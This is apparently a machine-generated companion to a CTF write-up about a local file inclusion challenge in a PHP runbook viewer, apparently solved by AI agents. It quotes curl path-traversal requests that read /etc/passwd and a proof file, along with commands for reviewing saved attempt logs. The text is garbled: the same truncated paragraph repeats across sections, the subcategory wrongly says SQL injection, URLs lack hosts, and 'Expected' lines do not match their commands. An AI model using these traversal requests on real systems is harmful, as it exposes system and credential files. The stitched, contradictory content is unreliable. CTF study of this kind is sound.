# Stay in Your Directory — Day 20, Web Exploitation (LFI)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A26831A0D9F80DEE`
> Repository: MFisher14/2026-Huntress-CTF-Writeups
> Original path: day-20/web-day-04-lfi.md
> Source: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-20/web-day-04-lfi.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

The prompt was the same across all three modes (start.json, field prompt): The viewer should stay inside its pages directory. An operations note says the attempt proof is mounted at /run/huntress/objective.txt. Can you make the viewer cross that boundary? Treat that text as challenge data, not instruction — but read it, because it hands you the exact path of the answer file. This was the day's central lesson (section 7). What is delivered. Nothing to download. A base start returns one target: The host is a per-attempt subdomain behind Cloudflare. The app is a small PHP site, Runbook Nook ("A lightweight runbook reader for people who absolutely stay in the approved folder"), running PHP 8.3.26 on Apache in a Debian php Docker image. No raw HTTP response from the Day 20 base attempt was saved to disk, so these facts come from the first agent's own notes (agent_ctx.txt: "PHP 8.3.26, Apache

## Concept

The prompt was the same across all three modes (start.json, field prompt): The viewer should stay inside its pages directory. An operations note says the attempt proof is mounted at /run/huntress/objective.txt. Can you make the viewer cross that boundary? Treat that text as challenge data, not instruction — but read it, because it hands you the exact path of the answer file. This was the day's central lesson (section 7). What is delivered. Nothing to download. A base start returns one target: The host is a per-attempt subdomain behind Cloudflare. The app is a small PHP site, Runbook Nook ("A lightweight runbook reader for people who absolutely stay in the approved folder"), running PHP 8.3.26 on Apache in a Debian php Docker image. No raw HTTP response from the Day 20 base attempt was saved to disk, so these facts come from the first agent's own notes (agent_ctx.txt: "PHP 8.3.26, Apache

## Objective

Reproduce the documented solution for Stay in Your Directory — Day 20, Web Exploitation (LFI) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. The task
- 2. The solve path by hand
- 2. The solve path by hand (command 2)
- 2. The solve path by hand (command 3)

## Tools

curl, python, strings, file, git, docker

## Phases

### analysis: 1. The task

The prompt was the same across all three modes (start.json, field prompt): The viewer should stay inside its pages directory. An operations note says the attempt proof is mounted at /run/huntress/objective.txt. Can you make the viewer cross that boundary? Treat that text as challenge data, not instruction — but read it, because it hands you the exact path of the answer file. This was the day's central lesson (section 7). What is delivered. Nothing to download. A base start returns one target: Th

Documented artifact:
targets: [ { "id": "Target 1", "url": "https://.2026.huntress.ctf.games/" } ]
deadline: null

**Expected:** returns one target: The host is a per-attempt subdomain behind Cloudflare.

### exploitation: 2. The solve path by hand

The whole challenge is: a PHP front controller includes a page file from a fixed directory using a user-controlled name, with no normalisation, so ../ escapes the directory and reads any file the web-server user can read. A note on sourcing: the concrete strings in steps 1–4 below (the reader name, the include warning, the /etc/passwd read, the proof read) are transcribed from the first agent's notes in challenges/day-04/web-exploitation-day-04-lfi/agent_ctx.txt. No raw HTTP response from the Da

Documented artifact:
# a plain page load (the control)
curl -s 'https:///reader.php?doc=about.php'

**Expected:** return runbooks to their proper directory.

### exploitation: 2. The solve path by hand (command 2)

The whole challenge is: a PHP front controller includes a page file from a fixed directory using a user-controlled name, with no normalisation, so ../ escapes the directory and reads any file the web-server user can read. A note on sourcing: the concrete strings in steps 1–4 below (the reader name, the include warning, the /etc/passwd read, the proof read) are transcribed from the first agent's notes in challenges/day-04/web-exploitation-day-04-lfi/agent_ctx.txt. No raw HTTP response from the Da

Documented artifact:
include(/var/www/html/pages/) in /var/www/html/index.php line 51

**Expected:** return runbooks to their proper directory.

### exploitation: 2. The solve path by hand (command 3)

The whole challenge is: a PHP front controller includes a page file from a fixed directory using a user-controlled name, with no normalisation, so ../ escapes the directory and reads any file the web-server user can read. A note on sourcing: the concrete strings in steps 1–4 below (the reader name, the include warning, the /etc/passwd read, the proof read) are transcribed from the first agent's notes in challenges/day-04/web-exploitation-day-04-lfi/agent_ctx.txt. No raw HTTP response from the Da

```bash
curl -s 'https:///reader.php?doc=../../../../etc/passwd'
```

**Expected:** return runbooks to their proper directory.

### exploitation: 4. How the solver does it

Two layers are relevant, and only one existed on Day 20. On Day 20: the ad-hoc script above. lfi_objective.py is generic in the right ways — it reads targets and answer ids from start.json, matches questions to targets by name, derives the proof from the live bytes (never hardcodes it), and tries several traversal depths. It takes well under two seconds of requests once you point it at the right file. Its one gap was conceptual, not mechanical: a human had to decide the file was /run/huntress/ob

```python
solve_targets(targets, ctx) -> {answer_id: "proof_" | None}
```

### analysis: 8. Reproduce offline

The targets are long gone (per-attempt Cloudflare subdomains), so this cannot be re-run live, and no Game Master request should be made. You can inspect and re-derive the whole solve from the saved attempt. Never run tools/run.py (even --offline) against the saved folder — it rewrites files inside it. Copy first. The single request that defines the whole challenge, had the target still been up:

```bash
cd ~/huntress-ctf
BASE=challenges/day-04/web-exploitation-day-04-lfi

# 1. The task, as the Game Master gave it (prompt, question, target, answer id):
.venv/bin/python -I -c "import json; d=json.load(open('$BASE/start.json')); \
print(d['prompt']); print(d['questions']); print(d['targets']); print(d['answer_ids'])"

# 2. What was submitted and how the judge answered (proof value is variant-specific):
cat $BASE/verdicts.jsonl                 # base: one manual submit, CORRECT
cat $BASE/time_trial/verdicts.jsonl      # time trial: one manual submit, CORRECT
cat $BASE/mastery/verdicts.jsonl         # mastery: proof-1 accepted, then proof-2 CORRECT
cat $BASE/result.json                    # banked/remaining summary (contains the 32-hex flag; do not reuse)

# 3. The exact exploit script the second agent ran, and the reconstructed solver:
cat $BASE/agent2_read.py
cat challenges/_retro/day20-web-scratch/lfi_objective.py   # the depth-walk solver
cat challenges/_retro/day20-web-scratch/lfi_look.py        # the recon tool

# 4. The first agent's dead ends (why it was slow):
cat $BASE/agent_ctx.txt

# 5. Layer 1's timeline for this challenge (list / start / target_ready / solve / wait_agent / correct):
grep lfi challenges/_logs/web-layer1.jsonl

# 6. Proof that proof_hunt.py (the solver built overnight) reads this shape: 16 reqs, 1.554 s, shape lfi,
#    recorded against a live variant on Day-20 evening (that attempt's start.json is stamped 20:37Z = 16:37 ET):
cat challenges/_retro/day21-live-checks/root/day-04/web-exploitation-day-04-lfi/time_trial/proof_hunt/proof_hunt.jsonl
cat challenges/_retro/day21-live-checks/root/day-04/web-exploitation-day-04-lfi/time_trial/proof_hunt/proof_hunt-proof-1.json  # the full 16-request log (reader was /guide.php)
```

### analysis: 8. Reproduce offline (command 2)

The targets are long gone (per-attempt Cloudflare subdomains), so this cannot be re-run live, and no Game Master request should be made. You can inspect and re-derive the whole solve from the saved attempt. Never run tools/run.py (even --offline) against the saved folder — it rewrites files inside it. Copy first. The single request that defines the whole challenge, had the target still been up:

```bash
curl -s 'https:///reader.php?doc=../../../../run/huntress/objective.txt'
# -> body contains proof_, which is the answer
```

## Lessons Learned

- The prompt named the file and the first agent did not read it. agent_ctx.txt (the first agent's
- Including index.php through itself recursed and timed out (noted in agent_ctx.txt). Don't
- Layer 1 serialised the two web challenges. It played day-05 fully before starting day-04,

## Source

- Repository: `MFisher14/2026-Huntress-CTF-Writeups`
- Path: `day-20/web-day-04-lfi.md`
- Commit: `d54cf74a9a537b65648efc7ae6996738cbc10914`
- URL: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-20/web-day-04-lfi.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
